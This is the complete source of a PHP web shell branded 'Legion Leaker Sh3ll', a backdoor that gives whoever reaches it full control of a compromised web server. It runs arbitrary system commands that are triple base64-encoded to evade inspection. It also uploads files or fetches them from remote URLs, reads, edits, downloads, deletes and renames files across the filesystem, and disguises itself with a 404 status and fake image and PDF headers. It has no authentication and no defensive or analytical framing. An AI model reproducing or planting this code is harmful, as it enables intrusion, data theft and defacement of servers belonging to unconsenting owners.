<?php
ob_start();
session_start();
error_reporting(0);
ini_set("display_errors", 0);
?>
?>%PDF- %GIF98; %PNG;<!doctypehtml><html><head><title>Legion Leaker Sh3ll</title><meta content="special_one"name="author"><meta content="width=device-width,initial-scale=1"name="viewport"><meta content="Crushed Is Batter Than Fixing"name="description"><meta content="Crushed Is Batter Than Fixing"property="og:description"><meta content="noindex"name="robots"><meta content="noindex"name="googlebot"><meta content="#000000"name="theme-color"></head><body bgcolor="#1f1f1f"text="#ffffff"><link href=""rel="stylesheet"type="text/css"><link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/5.13.0/css/all.min.css"rel="stylesheet"><style>@import url(https://fonts.googleapis.com/css?family=Dosis);@import url(https://fonts.googleapis.com/css?family=Bungee);body{font-family:Dosis,cursive;text-shadow:0 0 1px #757575;background-color:#080944}body::-webkit-scrollbar{width:12px}body::-webkit-scrollbar-track{background:#1f1f1f}body::-webkit-scrollbar-thumb{background-color:#1f1f1f;border:3px solid gray}#content tr:hover{background-color:#636263;text-shadow:0 0 10px #fff}#content .first{background-color:#25383c}#content .first:hover{background-color:#25383c;text-shadow:0 0 1px #757575}table{border:1px #000 dotted;table-layout:fixed;word-break:break-all}textarea{max-width:95%;max-height:100%;resize:none;outline:0;overflow:auto;background:0 0;color:#fff}textarea::-webkit-scrollbar{width:12px}textarea::-webkit-scrollbar-track{background:#1f1f1f}textarea::-webkit-scrollbar-thumb{background-color:#1f1f1f;border:3px solid gray}a{color:#fff;text-decoration:none}a:hover{color:gold;text-shadow:0 0 10px #fff}input,select,textarea{border:1px #000 solid;-moz-border-radius:5px;-webkit-border-radius:5px;border-radius:5px}.gas{background-color:#1f1f1f;color:#fff;cursor:pointer}select{background-color:transparent;color:#fff}select:after{cursor:pointer}.linka{background-color:transparent;color:#fff}.up{background-color:transparent;color:#fff}option{background-color:#1f1f1f}::-webkit-file-upload-button{background:0 0;color:#fff;border-color:#fff;cursor:pointer}</style><script>function setfilename(val) {
    filename = val.split('\\').pop().split('/').pop();
    document.getElementById('namanya').value = filename;
}

async function loadFile(file) {
    let text = await file.text();
    document.getElementById("bepasdata").innerHTML = text;
}</script><center><font face="Bungee"size="5"style="text-shadow:4px 4px 2px rgba(0,255,0,.6)">Legion Leaker Sh3ll</font></center><table align="center"border="0"cellpadding="3"cellspacing="1"width="100%"><tr><td>
<?php
if (function_exists("set_time_limit")) {
    @set_time_limit(0);
}

@http_response_code(404);
$_SESSION["sndt"] == false;
$disfunc = @ini_get("disable_functions");

if (empty($disfunc)) {
    $disf = "<font color='gold'>NONE</font>";
} else {
    $disf = "<font color='red'>" . $disfunc . "</font>";
}

function author() {
    echo "<center><br>Legion Leaker Team -" . date("Y") . "</center>";
    die;
}

function cekdir() {
    if (isset($_GET["path"])) {
        $lokasi = $_GET["path"];
    } else {
        $lokasi = getcwd();
    }
    if (is_writable($lokasi)) {
        return "<font color='green'>Writeable</font>";
    } else {
        return "<font color='red'>Writeable</font>";
    }
}

function cekroot() {
    if (is_writable($_SERVER["DOCUMENT_ROOT"])) {
        return "<font color='green'>Writeable</font>";
    } else {
        return "<font color='red'>Writeable</font>";
    }
}

function xrmdir($dir) {
    $items = scandir($dir);
    foreach ($items as $item) {
        if ($item === "." || $item === "..") {
            continue;
        }
        $path = $dir . "/" . $item;
        if (is_dir($path)) {
            xrmdir($path);
        } else {
            unlink($path);
        }
    }
    rmdir($dir);
}

function dunlut($file) {
    if (!is_readable($file)) {
        red("Cannot Download File / Unreadable File !");
        die;
    }
    header("Content-Description: File Transfer");
    header("Content-Type: application/octet-stream");
    header("Content-Disposition: attachment; filename=\"" . basename($file) . "\"");
    header("Expires: 0");
    header("Cache-Control: must-revalidate");
    header("Pragma: public");
    header("Content-Length: " . filesize($file));
    flush();
    readfile($file);
    die;
}

function owner($file) {
    if (function_exists("posix_getpwuid")) {
        $tod = @posix_getpwuid(fileowner($file));
        return "<center>" . $tod["name"] . "</center>";
    } else {
        return "<center>" . fileowner($file) . "</center>";
    }
}

function cekwrite($lokasi) {
    $izin = substr(sprintf("%o", fileperms($lokasi)), -4);
    if (is_writable($lokasi)) {
        return "<font color='green'>" . $izin . "</font>";
    } else {
        return "<font color='red'>" . $izin . "</font>";
    }
}

function ekse($komend, $lokasi) {
    if (!function_exists("proc_open")) {
        die("proc_open function disabled !");
    } elseif (!function_exists("base64_decode")) {
        die("base64_decode function disabled !");
    }
    $komen = base64_decode(base64_decode(base64_decode($komend)));
    $tod = @proc_open(
        $komen,
        array(0 => array("pipe", "r"), 1 => array("pipe", "w"), 2 => array("pipe", "r")),
        $pipes,
        $lokasi
    );
    echo "<textarea rows='25' cols='100'>" . htmlspecialchars(stream_get_contents($pipes[1])) . "</textarea><br><br>";
}

function ipserv() {
    if (empty($_SERVER["SERVER_ADDR"])) {
        return gethostbyname($_SERVER["SERVER_NAME"]);
        if (empty(gethostbyname($_SERVER["SERVER_NAME"]))) {
            return $_SERVER["SERVER_NAME"];
        }
    } else {
        return $_SERVER["SERVER_ADDR"];
    }
}

function cekfile($file) {
    return "<i class=\"fa fa-file\" style=\"color: #d6d4ce\"></i> ";
}

function filedate($file) {
    return date("F d Y g:i:s", filemtime($file));
}

function unzip($file, $lokasi) {
    if (!is_readable($file)) {
        red("Cannot Unzip File / Unreadable File !");
        die;
    } elseif (strpos(file_get_contents($file), "PK\x03\x04") === false) {
        red("This isn't Zip File !");
        die;
    }
    $zip = new ZipArchive();
    $res = $zip->open($file);
    if ($res == true) {
        $zip->extractTo($lokasi);
        $zip->close();
        green("Success Unzip File !");
    } else {
        red("Failed to Unzip File !");
    }
}

function green($text) {
    echo "<center><font color='green'>" . $text . "</center></font>";
}

function red($text) {
    echo "<center><font color='red'>" . $text . "</center></font>";
}

echo "Server IP : <font color='gold'>" . ipserv() . "</font> &nbsp;/&nbsp; Your IP : <font color='gold'>" . $_SERVER["REMOTE_ADDR"] . "</font><br>";
echo "Web Server : <font color='gold'>" . $_SERVER["SERVER_SOFTWARE"] . "</font><br>";
echo "System : <font color='gold'>" . php_uname() . "</font><br>";
echo "User : <font color='gold'>" . @get_current_user() . "&nbsp;</font>( <font color='gold'>" . @getmyuid() . "</font>)<br>";
echo "PHP Version : <font color='gold'>" . @phpversion() . "</font><br>";
echo "Disable Function : " . $disf . "</font><br>";
echo "MySQL : ";
if (function_exists("mysql_connect")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; Perl : ";
if (file_exists("/usr/bin/perl")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; Python : ";
if (file_exists("/usr/bin/python2")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; cURL : ";
if (function_exists("curl_init")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; WGET : ";
if (file_exists("/usr/bin/wget")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}

foreach ($_POST as $key => $value) {
    $_POST[$key] = stripslashes($value);
}

if (isset($_GET["path"])) {
    $lokasi = $_GET["path"];
    $lokdua = $_GET["path"];
} else {
    $lokasi = getcwd();
    $lokdua = getcwd();
}

$lokasi = str_replace("\\", "/", $lokasi);
$lokasis = explode("/", $lokasi);
$lokasinya = @scandir($lokasi);

echo "<br>Directory (" . cekwrite($lokasi) . ") : &nbsp;";
foreach ($lokasis as $id => $lok) {
    if ($lok == '' && $id == 0) {
        $a = true;
        echo "<a href=\"?path=/\">/</a>";
        continue;
    }
    if ($lok == '') {
        continue;
    }
    echo "<a href=\"?path=";
    for ($i = 0; $i <= $id; $i++) {
        echo "{$lokasis[$i]}";
        if ($i != $id) {
            echo "/";
        }
    }
    echo "\">" . $lok . "</a>/";
}

echo "</td></tr><tr><td>";

if (isset($_POST["upwkwk"])) {
    if ($_POST["dirnya"] == "2") {
        $lokasi = $_SERVER["DOCUMENT_ROOT"];
    }
    if (isset($_POST["berkasnya"])) {
        $data = @file_put_contents(
            $lokasi . "/" . $_FILES["berkas"]["name"],
            @file_get_contents($_FILES["berkas"]["tmp_name"])
        );
        if (file_exists($lokasi . "/" . $_FILES["berkas"]["name"])) {
            echo "File Uploaded ! &nbsp;<font color='gold'><i>" . $lokasi . "/" . $_FILES["berkas"]["name"] . "</i></font><br><br>";
        } else {
            echo "<font color='red'>Failed to Upload !<br><br>";
        }
    } elseif (isset($_POST["linknya"])) {
        if (empty($_POST["namalink"])) {
            die("Filename cannot be empty !");
        }
        if ($_POST["dirnya"] == "2") {
            $lokasi = $_SERVER["DOCUMENT_ROOT"];
        }
        $data = @file_put_contents(
            $lokasi . "/" . $_POST["namalink"],
            @file_get_contents($_POST["darilink"])
        );
        if (file_exists($lokasi . "/" . $_POST["namalink"])) {
            echo "File Uploaded ! &nbsp;<font color='gold'><i>" . $lokasi . "/" . $_POST["namalink"] . "</i></font><br><br>";
        } else {
            echo "<font coloer='red'>Failed to Upload !<br><br>";
        }
    } elseif (isset($_POST["bepas"])) {
        $bepasdata = $_POST["bepasdata"];
        $bepasnama = $_POST["bepasnama"];
        if ($bepasdata) {
            echo "string";
        }
        @file_put_contents($lokasi . "/" . $bepasnama, $bepasdata);
        if (file_exists($lokasi . "/" . $bepasnama)) {
            echo "File Uploaded ! &nbsp;<font color='gold'><i>" . $lokasi . "/" . $bepasnama . "</i></font><br><br>";
        } else {
            echo "<font coloer='red'>Failed to Upload !<br><br>";
        }
    }
}

echo "</table><br>";
echo "<table width=\"100%\" border=\"0\" cellpadding=\"3\" cellspacing=\"1\" align=\"center\">";
echo "<th>[ &nbsp;<a href=\"" . $_SERVER["SCRIPT_NAME"] . "\">Home</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $lokasi . "&komend=gaskan\">C0mmand</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $lokasi . "&upload=gaskan\">Upload File</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $lokasi . "&memek=gaskan\">Lock Sh3ll</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $lokasi . "&logout=gaskan\">Logout</a>&nbsp; ]</th>";
echo "</table><br>";

if (isset($_GET["fileloc"])) {
    echo "<tr><td>Current File : " . $_GET["fileloc"];
    echo "</tr></td></table><br/>";
    echo "<pre>" . htmlspecialchars(file_get_contents($_GET["fileloc"])) . "</pre>";
    author();
} elseif (isset($_GET["pilihan"]) && $_POST["pilih"] == "hapus") {
    if (is_dir($_POST["path"])) {
        xrmdir($_POST["path"]);
        if (file_exists($_POST["path"])) {
            red("Failed to delete Directory !");
        } else {
            green("Delete Directory Success !");
        }
    } elseif (is_file($_POST["path"])) {
        @unlink($_POST["path"]);
        if (file_exists($_POST["path"])) {
            red("Failed to Delete File !");
        } else {
            green("Delete File <i>" . basename($_POST["path"]) . "</i> Success !");
        }
    }
} elseif (isset($_GET["pilihan"]) && $_POST["pilih"] == "gantinama") {
    if (isset($_POST["gantin"])) {
        $ren = @rename($_POST["path"], $_POST["newname"]);
        if ($ren == true) {
            green("Change Name Success !");
        } else {
            red("Change Name Failed !");
        }
    }
    if (empty($_POST["name"])) {
        $namaawal = $_POST["newname"];
    } else {
        $namawal = $_POST["name"];
    }
    echo "<center>" . $_POST["path"] . "<br>";
    echo "<form method=\"post\">\n    New Name : <input name=\"newname\" type=\"text\" class=\"up\" size=\"20\" value=\"" . $namaawal . "\" />\n    <input type=\"hidden\" name=\"path\" value=\"" . $_POST["path"] . "\">\n    <input type=\"hidden\" name=\"pilih\" value=\"gantinama\">\n    <input type=\"submit\" value=\"Change\" name=\"gantin\" class=\"up\" style=\"cursor: pointer; border-color: #fff\"/>\n    </form>";
} elseif (isset($_GET["pilihan"]) && $_POST["pilih"] == "edit") {
    if (isset($_POST["gasedit"])) {
        $edit = @file_put_contents($_POST["path"], $_POST["src"]);
        if ($edit == true) {
            green("Edit File Success !");
        } else {
            red("Edit File Failed !");
        }
    }
    echo "<center>" . $_POST["path"] . "<br><br>";
    echo "<form method=\"post\">\n<textarea cols=80 rows=20 name=\"src\">" . htmlspecialchars(file_get_contents($_POST["path"])) . "</textarea><br>\n    <input type=\"hidden\" name=\"path\" value=\"" . $_POST["path"] . "\">\n    <input type=\"hidden\" name=\"pilih\" value=\"edit\">\n    <input type=\"submit\" value=\"Edit File\" name=\"gasedit\" />\n    </form><br>";
} elseif (isset($_GET["pilihan"]) && $_POST["pilih"] == "dunlut") {
    dunlut($_POST["path"]);
} elseif (isset($_GET["pilihan"]) && $_POST["pilih"] == "unzip") {
    unzip($_POST["path"], $lokasi);
} elseif ($_REQUEST["upload"] == "gaskan") {
    echo "<center>Upload File : ";
    echo "<form enctype=\"multipart/form-data\" method=\"post\">\n<input type=\"radio\" value=\"1\" name=\"dirnya\" checked>current_dir [ " . cekdir() . " ]\n<input type=\"radio\" value=\"2\" name=\"dirnya\" >document_root [ " . cekroot() . " ]\n<br>\n<input type=\"hidden\" name=\"upwkwk\" value=\"aplod\">\n<input type=\"file\" name=\"berkas\"><input type=\"submit\" name=\"berkasnya\" value=\"Upload\" class=\"up\" style=\"cursor: pointer; border-color: #fff\"><br><br>\nUpload File From Link :<br>\n<input type=\"text\" name=\"darilink\" class=\"up\" placeholder=\"https://anon7.xyz/upload.txt\">&nbsp;<input type=\"text\" name=\"namalink\" class=\"up\" size=\"3\" placeholder=\"file.txt\"><input type=\"submit\" name=\"linknya\" value=\"Upload\" class=\"up\" style=\"cursor: pointer; border-color: #fff\">\n<br><br>403 Upload File<br>\n<input type=\"file\" id=\"datanya\" onchange=\"setfilename(this.value); loadFile(this.files[0])\"/>\n<input type=\"hidden\" name=\"bepasnama\" id=\"namanya\">\n<textarea style=\"display: none\" id=\"bepasdata\" name=\"bepasdata\"></textarea>\n<input type=\"submit\" name=\"bepas\" value=\"Upload\" class=\"up\" style=\"cursor: pointer; border-color: #fff\">\n</form><br><br></center>";
} elseif ($_GET["komend"] == "gaskan") {
    echo "<center>";
    echo "<form method=\"post\" onsubmit=\"document.getElementById('komendnya').value = btoa(btoa(btoa(document.getElementById('komendnya').value)))\">\n    " . @get_current_user() . "@" . ipserv() . ":~ $ <input type=\"text\" name=\"komend\" id=\"komendnya\" style=\"background-color: #1f1f1f; color: #fff\">\n    <input type=\"submit\" name=\"eksekomend\" value=\" >> \" class=\"up\" style=\"cursor: pointer; border-color: #fff\">\n</form><br>";
    if (isset($_POST["eksekomend"])) {
        ekse($_POST["komend"], $lokasi);
    }
    echo "</center>";
} elseif ($_GET["memek"] == "gaskan") {
    $mass = fopen("legion.txt", "w");
    fwrite($mass, "https://t.me/LegioNLeaKeR");
    echo "<center><h1>Lock sh3ll</h1></center><div class=content><center><br>";
    echo "<b style='background:green;'>sh3ll LOCKED SUCCESSFULLY</b><br>";
} elseif ($_GET["logout"] == "gaskan") {
    session_destroy();
}

if (!is_readable($lokasi)) {
    die("<center>This directory is unreadable :(</center>");
}

echo "<div id=\"content\"><table width=\"100%\" border=\"0\" cellpadding=\"3\" cellspacing=\"1\" align=\"center\">\n<tr class=\"first\">\n<td><center>Name</center></td>\n<td><center>Size</center></td>\n<td><center>Last Modified</center></td>\n<td><center>Owner</center></td>\n<td><center>Permissions</center></td>\n<td><center>Options</center></td>\n</tr>";

foreach ($lokasinya as $dir) {
    if (!is_dir($lokasi . "/" . $dir) || $dir == ".") {
        continue;
    }
    echo "<tr>\n    <td><i class='fa fa-folder' style='color: #ffe19a'></i> <a href=\"?path=" . $lokasi . "/" . $dir . "\">" . $dir . "</a></td>\n    <td><center>--</center></td>\n    <td><center>" . filedate($lokasi . "/" . $dir) . "</center></td>\n    <td>" . owner($lokasi . "/" . $dir) . "</td>\n    <td><center>";
    if (is_writable($lokasi . "/" . $dir)) {
        echo "<font color=\"green\">";
    } elseif (!is_readable($lokasi . "/" . $dir)) {
        echo "<font color=\"red\">";
    }
    echo statusnya($lokasi . "/" . $dir);
    if (is_writable($lokasi . "/" . $dir) || !is_readable($lokasi . "/" . $dir)) {
        echo "</font>";
    }
    echo "</center></td><td><center><form method=\"POST\" action=\"?pilihan&path={$lokasi}\">\n    <select name=\"pilih\">\n    <option value=\"\"></option>\n    <option value=\"hapus\">Delete</option>\n    <option value=\"gantinama\">Rename</option>\n    </select>\n    <input type=\"hidden\" name=\"type\" value=\"dir\">\n    <input type=\"hidden\" name=\"name\" value=\"{$dir}\">\n    <input type=\"hidden\" name=\"path\" value=\"{$lokasi}/{$dir}\">\n    <input type=\"submit\" class=\"gas\" value=\">\" />\n    </form></center></td>\n    </tr>";
}

echo "<tr class=\"first\"><td></td><td></td><td></td><td></td><td></td><td></td></tr>";

foreach ($lokasinya as $file) {
    if (!is_file("{$lokasi}/{$file}")) {
        continue;
    }
    $size = filesize("{$lokasi}/{$file}") / 1024;
    $size = round($size, 3);
    if ($size >= 1024) {
        $size = round($size / 1024, 2) . " MB";
    } else {
        $size = $size . " KB";
    }
    echo "<tr>\n<td>" . cekfile($lokasi . "/" . $file) . "<a href=\"?fileloc={$lokasi}/{$file}&path={$lokasi}\">{$file}</a></td>\n<td><center>" . $size . "</center></td>\n<td><center>" . filedate($lokasi . "/" . $file) . "</center></td>\n<td>" . owner($lokasi . "/" . $file) . "</td>\n<td><center>";
    if (is_writable("{$lokasi}/{$file}")) {
        echo "<font color=\"green\">";
    } elseif (!is_readable("{$lokasi}/{$file}")) {
        echo "<font color=\"red\">";
    }
    echo statusnya("{$lokasi}/{$file}");
    if (is_writable("{$lokasi}/{$file}") || !is_readable("{$lokasi}/{$file}")) {
        echo "</font>";
    }
    echo "</center></td><td><center>\n<form method=\"post\" action=\"?pilihan&path={$lokasi}\">\n<select name=\"pilih\">\n<option value=\"\"></option>\n<option value=\"hapus\">Delete</option>\n<option value=\"dunlut\">Download</option>\n<option value=\"gantinama\">Rename</option>\n<option value=\"edit\">Edit</option>";
    if (class_exists("ZipArchive")) {
        echo "<option value=\"unzip\">Unzip</option>";
    }
    echo "</select>\n<input type=\"hidden\" name=\"type\" value=\"file\">\n<input type=\"hidden\" name=\"name\" value=\"{$file}\">\n<input type=\"hidden\" name=\"path\" value=\"{$lokasi}/{$file}\">\n<input type=\"submit\" class=\"gas\" value=\">\" />\n</form></center></td>\n</tr>";
}

echo "</tr></td></table></table>";
author();

function statusnya($file) {
    $izin = substr(sprintf("%o", fileperms($file)), -4);
    return $izin;
}
?>
```[cite: 1]